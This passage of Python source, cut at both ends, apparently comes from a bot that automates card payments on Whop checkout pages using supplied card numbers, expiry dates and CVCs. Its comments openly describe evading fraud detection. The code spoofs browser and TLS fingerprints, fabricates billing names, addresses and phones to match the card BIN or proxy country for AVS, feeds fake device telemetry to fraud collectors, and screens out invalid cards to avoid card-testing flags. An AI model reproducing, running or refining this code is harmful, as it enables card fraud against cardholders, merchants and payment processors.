    # session) and pre-seed the ajs_anonymous_id cookie so the analytics
    # identity is stable rather than a per-run UUID.
    if not session.cookies.get('ajs_anonymous_id'):
        try:
            session.get(
                'https://segcdn.whop.com/analytics.js/v1/None/analytics.min.js',
                headers={
                    'accept': '*/*',
                    'sec-fetch-dest': 'script',
                    'sec-fetch-mode': 'no-cors',
                    'sec-fetch-site': 'cross-site',
                },
                timeout=10,
            )
        except Exception:
            pass
        # Pre-seed the analytics identity. A fresh UUID per run is a velocity
        # signal; a stable one looks like a returning visitor. The same value
        # also goes in Whop's own `whop_anonymous_id` cookie — the checkout
        # XHRs carry no `x-whop-anonymous-id` header, only the cookie.
        session.cookies.set('ajs_anonymous_id', identity['anonymous_id'],
                            domain='.whop.com', path='/')
    if not session.cookies.get('whop_anonymous_id'):
        session.cookies.set('whop_anonymous_id', identity['anonymous_id'],
                            domain='.whop.com', path='/')


def _extract_amount_from_next_data(html_text):
    """Parse the `__NEXT_DATA__` script JSON (Next.js page state) and pull
    (amount_str, val, currency) from props.pageProps. Recursively scans for
    Whop's known price fields since the schema shifts between page types.

    Also handles Next.js RSC flight data (`self.__next_f.push([1, "..."])`
    chunks), which is what current Whop checkout pages use instead of the
    classic __NEXT_DATA__ blob. The flight-data strings are JSON-decoded and
    concatenated, then scanned for `final_price.initial` in object form."""
    amount = None
    currency = None
    price_keys = ('initial_price', 'final_price', 'total_due_now_cents',
                  'total_price', 'renewal_price', 'price')
    currency_keys = ('currency', 'currency_code', 'iso_currency')

    # --- Attempt 1: classic __NEXT_DATA__ script tag ---
    m = re.search(r'<script[^>]*id="__NEXT_DATA__"[^>]*>(.*?)</script>',
                  html_text, re.DOTALL)
    if m:
        try:
            data = json.loads(m.group(1))
            page_props = data.get('props', {}).get('pageProps', {})
            if isinstance(page_props, dict):
                def _walk(node):
                    nonlocal amount, currency
                    if isinstance(node, dict):
                        for k, v in node.items():
                            if amount is None and k in price_keys:
                                n = _as_number(v)
                                if n is not None:
                                    amount = n
                                elif isinstance(v, dict):
                                    n = _as_number(v.get('initial'))
                                    if n is not None:
                                        amount = n
                            if (currency is None and k in currency_keys
                                    and isinstance(v, str) and len(v) == 3):
                                currency = v.upper()
                            _walk(v)
                    elif isinstance(node, list):
                        for item in node:
                            _walk(item)
                _walk(page_props)
        except ValueError:
            pass

    # --- Attempt 2: RSC flight data chunks ---
    # Current Whop pages ship data as <script>self.__next_f.push([1,"..."])</script>
    # Each string arg is a JSON-encoded string; concatenated they form the RSC
    # payload. We decode each, join, then regex-scan for the price object.
    if amount is None:
        flight_parts = re.findall(
            r'self\.__next_f\.push\(\[1,"(.*?)"\]\)', html_text, re.DOTALL)
        if flight_parts:
            flight_text = ''
            for part in flight_parts:
                try:
                    flight_text += json.loads('"' + part + '"')
                except ValueError:
                    pass
            if flight_text:
                # Object form: "final_price":{"status":"ready","initial":1000,...}
                # Also check raw_price which holds the pre-discount price.
                for key in ('final_price', 'raw_price', 'initial_price',
                            'renewal_price'):
                    m = re.search(
                        rf'"{key}"\s*:\s*\{{[^}}]*"initial"\s*:\s*(\d+)',
                        flight_text)
                    if m:
                        n = int(m.group(1))
                        if n > 0:
                            amount = float(n)
                            break
                    # Scalar form: "initial_price":1000
                    m = re.search(rf'"{key}"\s*:\s*(\d+)', flight_text)
                    if m:
                        n = int(m.group(1))
                        if n > 0:
                            amount = float(n)
                            break
                # Fallback: if final_price.initial is 0 but raw_price.initial
                # is > 0, we already caught it above. If both are 0, the plan
                # is genuinely free — show $0.00.
                if amount is None:
                    m = re.search(
                        r'"final_price"\s*:\s*\{[^}]*"initial"\s*:\s*(\d+)',
                        flight_text)
                    if m:
                        amount = float(int(m.group(1)))
                if currency is None:
                    m = re.search(r'"currency"\s*:\s*"([A-Za-z]{3})"', flight_text)
                    if m:
                        currency = m.group(1).upper()

    if amount is None:
        return None, None, currency
    # Whop's flight data stores the price in major units (dollars), not cents:
    # raw_price.initial=105 → $105.00, not $1.05.
    val = amount
    sym = '$' if currency == 'USD' else ''
    label = f'{sym}{val:.2f}{" " + currency if currency and currency != "USD" else ""}'
    return label.strip(), val, currency


def _extract_amount_from_html(html_text):
    """Pull (amount_str, val, currency) from a whop checkout page. Primary
    source is the `__NEXT_DATA__` JSON blob; falls back to regex over the
    RSC flight data. Whop's `/api/` state omits the price (only carries a
    nonce-y `amount:1`), so the entry-page HTML is the only reliable source."""
    if not html_text:
        return None, None, None
    label, val, currency = _extract_amount_from_next_data(html_text)
    if label:
        return label, val, currency
    amount = None
    for key in ('initial_price', 'final_price', 'total_due_now_cents',
                'total_price', 'renewal_price'):
        m = re.search(rf'\\?"{key}\\?"\s*:\s*(\d+)', html_text)
        if m:
            try:
                amount = int(m.group(1))
                if amount > 0:
                    break
            except ValueError:
                continue
    if currency is None:
        m = re.search(r'\\?"currency\\?"\s*:\s*\\?"([A-Z]{3})\\?"', html_text)
        if m:
            currency = m.group(1)
    if amount is None:
        return None, None, currency
    # Flight data / HTML regex both see major units (dollars), not cents.
    val = amount
    sym = '$' if currency == 'USD' else ''
    label = f'{sym}{val:.2f}{" " + currency if currency and currency != "USD" else ""}'
    return label.strip(), val, currency


def _as_number(v):
    """Coerce int/float/numeric-string to float; None otherwise. Booleans are
    explicitly rejected (bool is a subclass of int)."""
    if isinstance(v, bool):
        return None
    if isinstance(v, (int, float)):
        return float(v)
    if isinstance(v, str):
        s = v.strip()
        try:
            return float(s)
        except ValueError:
            return None
    return None


def _extract_amount(data):
    """Best-effort (amount_str, amount_float, currency) from a whop checkout
    state JSON blob. Whop reports price as integer minor units + currency code.
    Returns (None, None, None) if no recognizable price field is present.

    Restricted to fields Whop actually uses for real prices — generic root-level
    keys like `total`/`subtotal`/`amount` are skipped because they collide with
    quantity/index fields (Whop sends `subtotal=1` meaning 1 item, not $0.01).
    Accepts numeric strings — some Whop endpoints stringify money to preserve
    precision, and the older isinstance(int,float) check silently missed those."""
    if not isinstance(data, dict):
        return None, None, None
    plan = data.get('plan') if isinstance(data.get('plan'), dict) else {}
    checkout = data.get('checkout') if isinstance(data.get('checkout'), dict) else {}

    amount = None
    # Plan-scoped price fields first — these are the real Whop price fields.
    # Require >= 50 minor units ($0.50) so a stray "quantity=1" can't win.
    for k in ('initial_price', 'final_price', 'renewal_price'):
        n = _as_number(plan.get(k))
        if n is not None and n >= 50:
            amount = n
            break
    if amount is None:
        for src in (data, checkout):
            for k in ('total_due_now_cents', 'total_due_cents',
                      'total_price', 'grand_total', 'total_amount'):
                n = _as_number(src.get(k))
                if n is not None and n >= 50:
                    amount = n
                    break
            if amount is not None:
                break
    if amount is None:
        items = data.get('line_items') or plan.get('line_items')
        if isinstance(items, list) and items:
            total = 0.0
            for it in items:
                if not isinstance(it, dict):
                    continue
                for k in ('price', 'amount', 'total'):
                    n = _as_number(it.get(k))
                    if n is not None and n > 0:
                        total += n
                        break
            if total >= 50:
                amount = total

    currency = None
    for src in (data, plan, checkout):
        for k in ('currency', 'iso_currency', 'currency_code'):
            v = src.get(k)
            if isinstance(v, str) and v:
                currency = v.upper()
                break
        if currency:
            break

    if amount is None:
        return None, None, currency
    val = amount / 100
    sym = '$' if currency == 'USD' else ''
    label = f'{sym}{val:.2f}{" " + currency if currency and currency != "USD" else ""}'
    return label.strip(), val, currency


def run_checkout(checkout_id, card, email, proxies, poll_budget=None,
                 on_step=None, meta_out=None, identity=None, otp_fetcher=None,
                 otp_fetcher_body=None):
    """Run one full checkout attempt for a single card. Returns (kind, detail)
    — see checkout_outcome() for the kind vocabulary. poll_budget overrides the
    async processor-wait ceiling in seconds; None resolves to $WP_POLL_BUDGET
    or 600s. on_step, if given, is called with a short human-readable string at
    each pipeline stage — used by the bot to stream live progress. meta_out, if
    given, is a dict populated with side-channel info (amount, currency,
    merchant) discovered mid-checkout."""
    def _emit(msg):
        if on_step:
            try:
                on_step(str(msg))
            except Exception:
                pass

    if poll_budget is None:
        try:
            poll_budget = float(os.environ.get('WP_POLL_BUDGET', '600'))
        except ValueError:
            poll_budget = 600.0
    card_number, card_month, card_year, card_cvc = card
    # Wall clock of the whole run — reported in `browser_behavior_v1` the way
    # the real checkout reports on-page dwell time.
    _flow_started = time.monotonic()
    # Pre-flight the instrument itself: a card that can't pass Luhn gets
    # rejected by the PSP within seconds anyway, but firing it through
    # tokenize + submit is the textbook card-testing signature (velocity of
    # structurally-invalid PANs) that fraud stacks score highest. Fail fast,
    # zero Whop requests, no risk exposure.
    if not luhn_valid(card_number):
        line_warn('Card failed Luhn check — not submitting (card-testing signal)')
        _emit("Card failed Luhn check — rejected locally")
        return 'failed', 'luhn_invalid · card number failed checksum — not submitted'
    _emit(f"BIN lookup {card_number[:6]}…")

    with working('Looking up card BIN…'):
        bin_info = lookup_bin(card_number)
    detected = bin_info['country']
    if detected:
        meta = ' · '.join(x for x in (
            (bin_info['scheme'] or '').upper() or None,
            (bin_info['type'] or '').upper() or None,
            bin_info['bank'],
        ) if x)
        line_ok('BIN', f'{detected}  ·  {meta}   (via {bin_info["provider"]})')
        _emit(f"BIN → {detected} · {meta}")
    else:
        line_warn('BIN lookup failed — defaulting country to US')
        _emit("BIN lookup failed — defaulting to US")

    # ── Country selection: IP egress country wins ─────────────────────────
    # Fraud systems cross-check billing country against the IP geolocation.
    # A card BIN country ≠ IP country is an instant fraud flag. The proxy
    # egress country is what the payment processor sees as the customer's
    # location, so the billing address MUST match it. If we can't detect the
    # egress country (no proxy or lookup failed), fall back to BIN country.
    billing_country = detected or 'US'
    _egress_ip = None
    if proxies:
        try:
            with working('Detecting proxy egress country…'):
                _egress_ip, egress_country, egress_err = check_proxy(proxies)
            if egress_country:
                line_ok('Egress', f'{egress_country}  (IP {_egress_ip})')
                _emit(f"Egress IP → {egress_country}")
                billing_country = egress_country
            else:
                line_warn(f'Proxy egress lookup failed ({egress_err}) — using BIN country')
                _emit(f"Egress lookup failed — using {billing_country}")
        except Exception as _exc:
            line_warn(f'Proxy egress error — using BIN country')
            _emit(f"Egress error — using {billing_country}")
    else:
        # No proxy still has an egress IP (the host's). The device collector
        # reports the reflexive address, so having one for the payload also
        # proves the run came from somewhere rather than nowhere.
        try:
            _egress_ip, _egress_country, _ = check_proxy(None)
            if _egress_country and not detected:
                billing_country = _egress_country
        except Exception:
            _egress_ip = None

    country = billing_country
    # Derive billing name from the email localpart so email↔name correlate
    # (a mismatch is a medium-risk flag). Falls back to random pool name.
    name = derive_name_from_email(email, country) or generate_name(country)
    # Prefer real Nominatim-backed addresses; for US cards, bias toward the
    # issuing bank's home state to improve AVS partial-match odds.
    addr = generate_address_for_bin(country, bin_info)
    line1 = addr['line1']
    line2 = addr.get('line2')
    city, state, postal = addr['city'], addr['state'], addr['postal']
    _emit(f"Address → {line1}, {city}, {state} {postal}")
    # Generate a phone number matching the billing country/state — the real
    # Whop address form includes phone; omitting it is a mild anomaly.
    phone = _generate_phone(country, state)

    defaults = COUNTRY_DEFAULTS.get(country, COUNTRY_DEFAULTS['US'])
    timezone = defaults['timezone']
    language = defaults['language']
    browser_time_difference = js_tz_offset(timezone, defaults['tz_east_min'])
    languages = [language, language.split('-')[0]]
    accept_language = f'{language},{language.split("-")[0]};q=0.9'

    identity = identity or generate_identity()
    # Per-device-context identity: `device_key` (uid + proxy hash, set by the
    # callers in main.py) scopes the persisted collector ids so different
    # buyers don't share one device identity. Also pins the anonymous id to
    # the same scope — a reused stored_id next to a fresh anonymous id is
    # itself inconsistent.
    _device_key = identity.get('device_key')
    if _device_key:
        identity['anonymous_id'] = _persisted_anonymous_id(_device_key)
    # Align the identity with the harvested collector template BEFORE any
    # payload is built: the template's WebGL strings are the real
    # gl.getParameter() output of the Chromium that produced the fingerprint,
    # so a random GPU pool entry next to the template's p209/p210 would
    # contradict itself within one payload.
    align_identity_with_template(identity)
    bt_element_id = str(uuid.uuid4())

    # curl_cffi Chrome-impersonated session — see import note at top. A plain
    # requests session gets a Cloudflare challenge page (HTTP 200, no session
    # data) which fails extract_session. TLS fingerprint must match the UA:
    # desktop uses chrome136, mobile uses chrome131_android.
    impersonate = 'chrome131_android' if identity['is_mobile'] else 'chrome136'
    session = cffi_requests.Session(impersonate=impersonate)
    if proxies:
        session.proxies.update(proxies)
    session.headers.update({
        'user-agent': identity['user_agent'],
        'accept-language': accept_language,
        'sec-ch-ua': identity['sec_ch_ua'],
        'sec-ch-ua-mobile': identity['sec_ch_ua_mobile'],
        'sec-ch-ua-platform': identity['sec_ch_ua_platform'],
        # Server advertises `accept-ch: DPR` on the prime response, so a real
        # Chrome sends this hint on subsequent requests.
        'sec-ch-dpr': f"{identity['device_pixel_ratio']:g}",
    })

    # Direct checkout links can carry an affiliate ref (?a=ref) — keep it on
    # the prime request so the server sets the affiliate_code attribution
    # cookie and the affiliate gets credited on conversion.
    affiliate_qs = ''
    if '?' in checkout_id:
        checkout_id, _aqs = checkout_id.split('?', 1)
        affiliate_qs = '?' + _aqs
        _emit(f"Affiliate ref → {_aqs.split('=', 1)[-1]}")

    # ── Mount source ───────────────────────────────────────────────────
    # POST /checkout_sessions takes exactly one of `items`,
    # `checkout_configuration` or `link` (server error
    # mount_source_required). Plan links mount items; a saved configuration
    # (ch_…, minted by the in-house farmer) mounts directly; product links
    # (company/product) go through `link` + page_route and the server resolves
    # the plan itself — no more scraping the SPA shell for a plan id.
    if '/' in checkout_id:
        mount = {'link': f'/{checkout_id.lstrip("/")}{affiliate_qs}',
                 'page_route': 'product'}
    elif checkout_id.startswith('ch_'):
        mount = {'checkout_configuration': checkout_id}
    else:
        mount = {'items': [{'variant': checkout_id, 'quantity': 1}]}

    # ── Prime the checkout page (sets the __cf_bm / whop_sig_id cookies) ──
    entry_url = f'https://whop.com/checkout/{checkout_id}/{affiliate_qs}'
    _emit("Priming checkout page…")
    with working('Priming checkout · fetching cookies…'):
        prime = session.get(
            entry_url,
            headers={
                'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8',
                'sec-fetch-dest': 'document',
                'sec-fetch-mode': 'navigate',
                'sec-fetch-site': 'none',
                'upgrade-insecure-requests': '1',
            },
            timeout=_HTTP_TIMEOUT,
        )
    if prime.status_code != 200:
        _emit(f"Prime failed (HTTP {prime.status_code})")
        return 'failed', f'checkout page returned HTTP {prime.status_code}'

    # ── Create a checkout session via POST /checkout_sessions ────────────
    # The session id + client_secret are returned by the API — they are no
    # longer embedded in the page (the checkout is a Vite SPA on the REST
    # API now; the old TSR route only serves HTML).
    csrf = session.cookies.get('__Host-whop-core.csrf-token', '')
    # `x-ssk` is the `_whop_ssk` cookie: a client-generated UUID the SDK mints on
    # first use (Max-Age 1200, SameSite=Lax), falling back to `whop-core.ssk`.
    # It links every request to one client, so a run must send the SAME value on
    # all of them — an absent/rotating one is a strong synthetic tell.
    ssk = (session.cookies.get('_whop_ssk')
           or session.cookies.get('whop-core.ssk'))
    if ssk:
        _emit(f"SSK reused → {ssk[:8]}…")
    else:
        ssk = str(uuid.uuid4())
        session.cookies.set('_whop_ssk', ssk, domain='.whop.com', path='/')
        _emit(f"SSK minted → {ssk[:8]}…")

    # The deployed SPA talks to the v1 API with the newest pinned API version,
    # the private schema flag and the Fern runtime headers — and sends an EMPTY
    # referer (its own referrer policy). Every one of those is part of the
    # request signature the server sees, so mirror it exactly.
    create_headers = {
        'accept': '*/*',
        'content-type': 'application/json',
        'origin': 'https://whop.com',
        'referer': '',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-origin',
        'Api-Version-Date': API_VERSION_DATE,
        'whop-private-schema': 'true',
        'x-fern-runtime': 'browser',
        'x-fern-language': 'JavaScript',
        'x-fern-runtime-version': identity['user_agent'],
    }
    if csrf:
        create_headers['x-csrf'] = csrf
    if ssk:
        create_headers['x-ssk'] = ssk

    _emit("Creating checkout session…")
    with working('Creating checkout session…'):
        create_resp = post_with_challenge(
            session, API_SESSIONS, headers=create_headers,
            emit=_emit, json=mount, timeout=30,
        )
    # A product route the server can't resolve comes back
    # `invalid_checkout_link` / `plan_not_found`. Fall back to any plan id in
    # the primed page, then mount items directly.
    if 'link' in mount and create_resp.status_code in (400, 404):
        m = (re.search(r'[\\"]plan[\\"]?\s*:\s*[\\"]?(plan_[A-Za-z0-9]{8,})',
                       prime.text)
             or re.search(r'(plan_[A-Za-z0-9]{8,})', prime.text))
        if m:
            checkout_id = m.group(1)
            _emit(f"Link mount rejected — resolved plan {checkout_id}")
            with working('Creating checkout session…'):
                create_resp = post_with_challenge(
                    session, API_SESSIONS,
                    headers=create_headers,
                    emit=_emit,
                    json={'items': [{'variant': checkout_id, 'quantity': 1}]},
                    timeout=30,
                )
    if create_resp.status_code != 201:
        _emit(f"Session create failed (HTTP {create_resp.status_code})")
        try:
            _t = create_resp.text or ''
            print(f"[wp-debug] create HTTP {create_resp.status_code} body={_t[:300]!r}", flush=True)
        except Exception:
            pass
        return 'failed', (f'could not create checkout session (HTTP '
                          f'{create_resp.status_code}) — {create_resp.text[:200]}')
    session_data = create_resp.json()
    session_id = session_data.get('id')
    # `client_secret` supersedes the old `secret` JWT; it authorizes every
    # later call on this session as a query param.
    session_secret = session_data.get('client_secret') or session_data.get('secret')
    seller_id = (session_data.get('seller') or {}).get('id') or ''
    if not session_id or not session_secret:
        _emit("Session create returned no id/secret")
        return 'failed', 'checkout session created but missing id or secret'
    _emit(f"Session → {session_id[:14]}…")
    line_ok('Session', session_id)

    # ── Geo alignment: BIN country first, session currency as the fallback ──
    # Whop prices a session in the buyer's IP locale — NOT from the BIN or the
    # billing address — and the server then taxes/quotes from the billing
    # address. A billing country that disagrees with the quote currency is a
    # pre-flight risk reject ("For security reasons…", stage before_checkout)
    # that never reaches the PSP, so the two must agree.
    # Obeying the session geo alone means a datacenter/VPS egress (IN here)
    # forces INR billing and an Indian address onto a US-issued card: currency,
    # billing country and BIN country then disagree and the issuer sees an AVS /
    # geo mismatch. The session accepts `PATCH {display_currency}` for anything
    # in `available_currencies` (the same call the page's currency switcher
    # makes), so prefer the CARD's currency and re-quote — billing country,
    # currency and BIN then all tell one story. If the seller doesn't offer it,
    # fall back to the session geo exactly as before.
    session_country = (
        (session_data.get('country') or '').strip().upper()
        or CURRENCY_COUNTRY.get(str(session_data.get('display_currency') or '').upper())
        or CURRENCY_COUNTRY.get(str((session_data.get('quote') or {}).get('currency') or '').upper())
        or None
    )
    available = {str(c).lower() for c in (session_data.get('available_currencies') or [])}
    target_country = detected or None
    target_currency = currency_for_country(target_country) if target_country else None
    if target_currency and available and target_currency.lower() not in available:
        target_currency = None
    if target_currency and target_country != session_country:
        current_cur = str(session_data.get('display_currency') or '').lower()
        if current_cur != target_currency.lower():
            _emit(f"Re-quoting session {current_cur.upper() or '?'} → {target_currency}"
                  f" (card country {session_country or '?'} → {target_country})")
            with working(f'Re-quoting in {target_currency}…'):
                rq = session.patch(
                    f'{API_SESSIONS}/{session_id}',
                    params={'client_secret': session_secret},
                    headers=create_headers,
                    json={'display_currency': target_currency.lower()},
                    timeout=_HTTP_TIMEOUT,
                )
            if rq.status_code == 200:
                new_data = rq.json()
                applied = str(new_data.get('display_currency') or '').lower()
                if applied == target_currency.lower():
                    session_data = new_data
                    line_ok('Currency', f'{target_currency} (card home currency)')
                    session_country = target_country
                else:
                    _emit(f"Re-quote ignored ({applied or 'unchanged'}) — keeping session currency")
            else:
                _emit(f"Re-quote HTTP {rq.status_code} — keeping session currency")
    if session_country and session_country != billing_country:
        line_warn(f'Geo mismatch: session={session_country} vs billing={billing_country} — realigning to session')
        _emit(f"Geo: session={session_country} vs billing={billing_country} — realigning")
        billing_country = session_country
        country = billing_country
        name = derive_name_from_email(email, country) or generate_name(country)
        addr = generate_address_for_bin(country, bin_info)
        line1 = addr['line1']
        line2 = addr.get('line2')
        city, state, postal = addr['city'], addr['state'], addr['postal']
        _emit(f"Address → {line1}, {city}, {state} {postal}")
        phone = _generate_phone(country, state)
        defaults = COUNTRY_DEFAULTS.get(country, COUNTRY_DEFAULTS['US'])
        timezone = defaults['timezone']
        language = defaults['language']
        languages = [language, language.split('-')[0]]
        accept_language = f'{language},{language.split("-")[0]};q=0.9'
        browser_time_difference = js_tz_offset(timezone, defaults['tz_east_min'])
        # bt_device_info goes into the Basis Theory tokenize headers — that
        # call happens after this point, so rebuild it with the new tz/lang.
        bt_device_payload = build_bt_device_payload(identity, timezone, languages)
        # Keep TLS session headers consistent with the realigned locale.
        session.headers['accept-language'] = accept_language
        _emit(f"Geo realigned → {country}")
    elif session_country:
        _emit(f"Geo OK: session={session_country}")

    # Extract the amount from the session quote. The API reports money as a
    # decimal string in major units ("10.00") — not the old minor-unit int.
    amt_label = None
    amt_val = None
    amt_cur = None
    breakdown = ((session_data.get('quote') or {}).get('breakdown') or {})
    raw_total = (breakdown.get('total') or {}).get('amount')
    currency = (str((breakdown.get('total') or {}).get('currency') or '')).upper()
    try:
        amount = float(raw_total) if raw_total is not None else None
    except (TypeError, ValueError):
        amount = None
    if amount:
        amt_val = amount
        sym = '$' if currency == 'USD' else ''
        amt_label = f'{sym}{amt_val:.2f}'
        if currency and currency != 'USD':
            amt_label += f' {currency}'
        _emit(f"Amount → {amt_label}")
        if meta_out is not None:
            meta_out['amount_str'] = amt_label
            meta_out['amount'] = amt_val
            meta_out['currency'] = currency
    checkout_url = f'https://whop.com/checkout/{session_id}/'
    checkout_api = f'{API_SESSIONS}/{session_id}'
    anonymous_id = (session.cookies.get('ajs_anonymous_id')
                    or session.cookies.get('whop_sig_id')
                    or identity['anonymous_id'])

    # CSRF token for write calls. The SPA reads it from
    # __Host-whop-core.csrf-token; the cookie is only present once the edge
    # mints one, so this stays optional.
    xsrf_token = csrf or None

    # ── Fraud-signal collectors first ─────────────────────────────────
    # In a real browser the Sardine/Radar collectors boot on page load and
    # the card is only tokenized once the buyer hits Pay — i.e. AFTER device
    # telemetry exists. A tokenize/confirm with zero device signals attached
    # is exactly the sequence anomaly fraud stacks score, so the collectors
    # fire before anything is sent.
    _fire_fraud_collectors(
        session, proxies, ssk, checkout_url, identity,
        accept_language, _emit,
        tz_name=timezone, tz_offset_min=defaults['tz_east_min'],
        language=language,
    )

    bt_trace_id = str(uuid.uuid4())
    bt_idempotency_key = str(uuid.uuid4())
    # The element posts the device info in the BT session body and as a
    # base64 header on every token call.
    bt_device_payload = build_bt_device_payload(identity, timezone, languages)
    bt_headers = {
        'accept': '*/*',
        'accept-language': accept_language,
        'BT-API-KEY': BT_API_KEY,
        'BT-TRACE-ID': bt_trace_id,
        'BT-IDEMPOTENCY-KEY': bt_idempotency_key,
        'BT-CLIENT-USER-AGENT': 'BasisTheoryJS/0.1.0',
        # The element base64-encodes the device JSON into this header (the SDK
        # does btoa(JSON.stringify(deviceInfo))) — raw JSON is silently
        # tolerated but is not what a browser sends.
        'bt-device-info': base64.b64encode(
            json.dumps(bt_device_payload, separators=(',', ':')).encode()).decode(),
        'content-type': 'application/json',
        'origin': 'https://js.basistheory.com',
        'priority': 'u=1, i',
        'referer': (
            # Pinned to the element build the live checkout loads.
            'https://js.basistheory.com/web-elements/2.18.0/hosted-elements/'
            f'data-element.html?element_id={bt_element_id}'
        ),
        'sec-ch-ua': identity['sec_ch_ua'],
        # Must match the identity — '?0' on an Android UA is a header-level
        # contradiction the processor's device collector can see.
        'sec-ch-ua-mobile': identity['sec_ch_ua_mobile'],
        'sec-ch-ua-platform': identity['sec_ch_ua_platform'],
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-origin',
        'sec-fetch-storage-access': 'active',
        'user-agent': identity['user_agent'],
    }
    _emit("Tokenizing card via Basis Theory…")
    with working('Tokenizing card · Basis Theory…'):
        # The card element's exact sequence (captured from the live checkout,
        # element build 2.18.0):
        #   1. POST js.basistheory.com/api/sessions
        #        body {deviceInfo}                       → {nonce, session_key}
        #   2. POST js.basistheory.com/api/tokens
        #        body {type:card, containers:[/card-assembly/sha256(nonce)/],
        #              expires_at, data:{number}}        → {id}
        #   3. POST whop.com/api/v1/payment_method_types/card/session
        #        body {account_id, nonce}   ← Whop authorises that container
        #   4. PATCH js.basistheory.com/api/tokens/{id}  {data:{expiration_month, expiration_year}}
        #   5. PATCH js.basistheory.com/api/tokens/{id}  {data:{cvc}}
        #   (the PATCHes authenticate with the SESSION key in `bt-api-key`)
        #
        # ponytail: a single-shot `POST /api/token-intents` looks equivalent
        # and returns a token id, but Whop cannot read the card out of it —
        # the confirmation token comes back with an empty card object and no
        # fingerprint. The payment is then created but never reaches the card
        # network, so the session sits in `processing` forever and the page
        # shows "Incomplete" with no money moved. The container/assembly flow
        # above is what makes Whop see "Mastercard •••• 4365".
        bt_base = 'https://js.basistheory.com/api'
        bt_token = None
        bt_payload = {}
        bt_fail = None
        # 1. BT session → nonce + session key
        try:
            sess_resp = session.post(
                f'{bt_base}/sessions',
                headers={**bt_headers, 'BT-IDEMPOTENCY-KEY': str(uuid.uuid4())},
                json={'deviceInfo': bt_device_payload},
                timeout=_HTTP_TIMEOUT,
            )
            sess_data = sess_resp.json() if sess_resp.status_code < 300 else {}
            bt_nonce = sess_data.get('nonce')
            bt_sess_key = sess_data.get('session_key') or sess_data.get('sessionKey')
            if not bt_nonce or not bt_sess_key:
                bt_fail = (f'BT session HTTP {sess_resp.status_code}: '
                           f'{sess_resp.text[:160]}')
        except Exception as exc:
            bt_fail = f'BT session error: {str(exc)[:160]}'
        # 2. Token into the container Whop will authorise
        if not bt_fail:
            container = ('/card-assembly/'
                         + hashlib.sha256(bt_nonce.encode()).hexdigest() + '/')
            try:
                tok_resp = session.post(
                    f'{bt_base}/tokens',
                    headers={**bt_headers, 'BT-IDEMPOTENCY-KEY': str(uuid.uuid4())},
                    json={
                        'type': 'card',
                        'data': {'number': card_number},
                        'containers': [container],
                        # Element expiry: now + 2h, ISO-8601 with a Z suffix.
                        # The margin is 2h, not 1h: the BT clock runs behind
                        # ours, and a +1h stamp lands in its past ("expires_at
                        # must be a future datetime") while the browser's +2h
                        # is accepted.
                        'expires_at': (
                            datetime.now(dt_timezone.utc) + timedelta(hours=2)
                        ).isoformat(timespec='milliseconds').replace('+00:00', 'Z'),
                    },
                    timeout=_HTTP_TIMEOUT,
                )
                tok_data = tok_resp.json() if tok_resp.status_code < 300 else {}
                bt_token = tok_data.get('id')
                bt_payload = tok_data
                if not bt_token:
                    bt_fail = (f'BT token HTTP {tok_resp.status_code}: '
                               f'{tok_resp.text[:160]}')
            except Exception as exc:
                bt_fail = f'BT token error: {str(exc)[:160]}'
        # 3. Whop authorises the container, then 4./5. the field PATCHes
        if not bt_fail:
            try:
                cs = session.post(
                    f'{API_BASE}/payment_method_types/card/session',
                    headers=create_headers,
                    json={'account_id': seller_id, 'nonce': bt_nonce},
                    timeout=_HTTP_TIMEOUT,
                )
                if cs.status_code >= 300:
                    _emit(f"Card session HTTP {cs.status_code} (non-fatal)")
            except Exception as exc:
                _emit(f"Card session error: {str(exc)[:80]}")
            patch_headers = {
                **bt_headers,
                # The PATCH authenticates with the SESSION key, not the
                # publishable key — same header name, different value.
                'BT-API-KEY': bt_sess_key,
                'content-type': 'application/merge-patch+json',
                'BT-IDEMPOTENCY-KEY': str(uuid.uuid4()),
            }
            for field, value, referer_page in (
                ('expiry', {'data': {'expiration_month': card_month,
                                     'expiration_year': card_year}},
                 'card-expiration-date-element.html'),
                ('cvc', {'data': {'cvc': card_cvc}},
                 'card-verification-code-element.html'),
            ):
                try:
                    r = session.patch(
                        f'{bt_base}/tokens/{bt_token}',
                        headers={**patch_headers, 'referer': (
                            'https://js.basistheory.com/web-elements/2.18.0/'
                            f'hosted-elements/{referer_page}'
                            f'?element_id={bt_element_id}')},
                        json=value, timeout=_HTTP_TIMEOUT,
                    )
                    if r.status_code >= 300:
                        _emit(f"BT {field} HTTP {r.status_code}")
                except Exception as exc:
                    _emit(f"BT {field} error: {str(exc)[:60]}")
    if not bt_token:
        _emit("Basis Theory tokenize failed")
        return 'failed', f'Basis Theory returned no token: {bt_fail or bt_payload}'
    line_ok('Card token', bt_token)
    _emit("Card tokenized")

    # Static API version date the deployed web client pins — omitting it
    # means Whop falls back to a default version, which mismatches the
    # cookie-bound client and reads as a synthetic replay.
    _api_version_date = API_VERSION_DATE
    whop_headers_base = {
        'accept': '*/*',
        'origin': 'https://whop.com',
        'priority': 'u=1, i',
        # The SPA sends an empty referer on its API calls — a filled-in
        # checkout URL is not what the server sees from the real client.
        'referer': '',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-origin',
        'whop-private-schema': 'true',
        'x-fern-runtime': 'browser',
        'x-fern-language': 'JavaScript',
        'x-fern-runtime-version': identity['user_agent'],
        'Api-Version-Date': _api_version_date,
    }
    if ssk:
        whop_headers_base['x-ssk'] = ssk
    # `client_secret` (not the retired `secret` JWT) authorizes every call on
    # this session, exactly like the SPA's own requests.
    params = {'client_secret': session_secret}
    # Publishable key learned mid-run (payment status / session payload) — reused
    # by the 3DS worker once found, so a later challenge doesn't re-scan.
    _stripe_pk_from_payment = {}

    def api_get():
        headers = {**whop_headers_base, **build_telemetry_headers()}
        return session.get(checkout_api, params=params, headers=headers,
                           timeout=_HTTP_TIMEOUT)

    # ── Form-fill window with continuous polling ───────────────────────
    # A real browser polls the checkout session at 500ms throughout the
    # form-fill window (WHOP.md §9: getRefetchInterval returns 500ms for
    # PROCESSING/PENDING). The old code slept 15-40s with zero polling —
    # the backend saw a suspiciously quiet gap. Now we poll at ~500ms
    # cadence during the fill, matching what a real browser does.
    # ponytail: the old loop incremented its elapsed counter by a flat 0.5
    # WITHOUT the poll's RTT, so the 15-40s window actually ran ~40-60% long
